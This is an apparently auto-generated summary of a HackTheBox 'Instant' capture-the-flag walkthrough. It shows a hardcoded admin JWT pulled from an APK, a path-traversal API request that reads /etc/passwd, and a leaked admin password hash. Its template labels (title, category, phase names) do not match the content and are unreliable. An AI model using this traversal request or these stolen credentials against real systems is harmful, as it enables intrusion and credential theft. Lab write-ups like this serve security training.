# Redirecting...

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-AC4714FB572F76D9`
> Repository: jesusgavancho/ctf11
> Original path: Hackthebox/Soluciones/Machines/Medium/Instant/Walkthrough.md
> Source: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/Medium/Instant/Walkthrough.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** CTF 11
**Difficulty:** 

## Description

Public ctf 11 write-up for Redirecting....

## Concept

Public ctf 11 write-up for Redirecting....

## Objective

Reproduce the documented solution for Redirecting... and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

burpsuite, curl, python, file, jadx

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

Documented artifact:
new OkHttpClient().newCall(new Request.Builder().url("http://mywalletv1.instant.htb/api/v1/view/profile").addHeader("Authorization", "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpZCI6MSwicm9sZSI6IkFkbWluIiwid2FsSWQiOiJmMGVjYTZlNS03ODNhLTQ3MWQtOWQ4Zi0wMTYyY2JjOTAwZGIiLCJleHAiOjMzMjU5MzAzNjU2fQ.v0qyyAqDSgyoNFHU7MgRQcDA0Bw99_8AEXKGtWZ6rYA").build()).enqueue(new Callback() { // from class: com.instantlabs.instant.AdminActivities.1 
 static final /* synthetic */ boolean $assertionsDisabled = false;

an admin JWT token hardcoded into the apk,and a sub-domain: mywalletv1.instant.htb

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

Documented artifact:
xml version="1.0" encoding="utf-8"?

mywalletv1.instant.htb

swagger-ui.instant.htb

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

Documented artifact:
GET /api/v1/admin/read/log?log_file_name=..%2F..%2F..%2F..%2F..%2F..%2F..%2Fetc%2Fpasswd HTTP/1.1
Host: swagger-ui.instant.htb
User-Agent: Mozilla/5.0 (X11; Linux aarch64; rv:109.0) Gecko/20100101 Firefox/115.0
Accept: application/json
Authorization: eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpZCI6MSwicm9sZSI6IkFkbWluIiwid2FsSWQiOiJmMGVjYTZlNS03ODNhLTQ3MWQtOWQ4Zi0wMTYyY2JjOTAwZGIiLCJleHAiOjMzMjU5MzAzNjU2fQ.v0qyyAqDSgyoNFHU7MgRQcDA0Bw99_8AEXKGtWZ6rYA
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate, br
Referer: http://swagger-ui.instant.htb/apidocs/
DNT: 1
Connection: close

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

Documented artifact:
"root:x:0:0:root:/root:/bin/bash\n","daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin\n","bin:x:2:2:bin:/bin:/usr/sbin/nologin\n",
.........
.........
.......
.....
...
..
.
"usbmux:x:103:46:usbmux daemon,,,:/var/lib/usbmux:/usr/sbin/nologin\n","sshd:x:104:65534::/run/sshd:/usr/sbin/nologin\n","shirohige:x:1001:1002:White Beard:/home/shirohige:/bin/bash\n","_laurel:x:999:990::/var/log/laurel:/bin/false\n"

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

Documented artifact:
shirohige@instant:~$ curl 127.0.0.1:8808

html

Redirecting...

You should be redirected automatically to the target URL: [/apidocs](/apidocs). If not, click the link.

shirohige@instant:~$ curl 127.0.0.1:8888
html

404 Not Found
Not Found
The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

Documented artifact:
Found /home/shirohige/projects/mywallet/Instant-Api/mywallet/instance/instant.db 
Found /var/lib/PackageKit/transactions.db

1, instantAdmin, admin@instant.htb, f0eca6e5-783a-471d-9d8f-0162cbc900db, pbkdf2:sha256:600000$I5bFyb0ZzD69pNX8$e9e4ea5c280e0766612295ab9bff32e5fa1de8f6cbb6586fab7ab7bc762bd978, 2024-07-23 00:20:52.529887, 87348, Admin, active

## Source

- Repository: `jesusgavancho/ctf11`
- Path: `Hackthebox/Soluciones/Machines/Medium/Instant/Walkthrough.md`
- Commit: `01e0979f6ff8b9a2c2e1c1184691caa743fb06ba`
- URL: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/Medium/Instant/Walkthrough.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
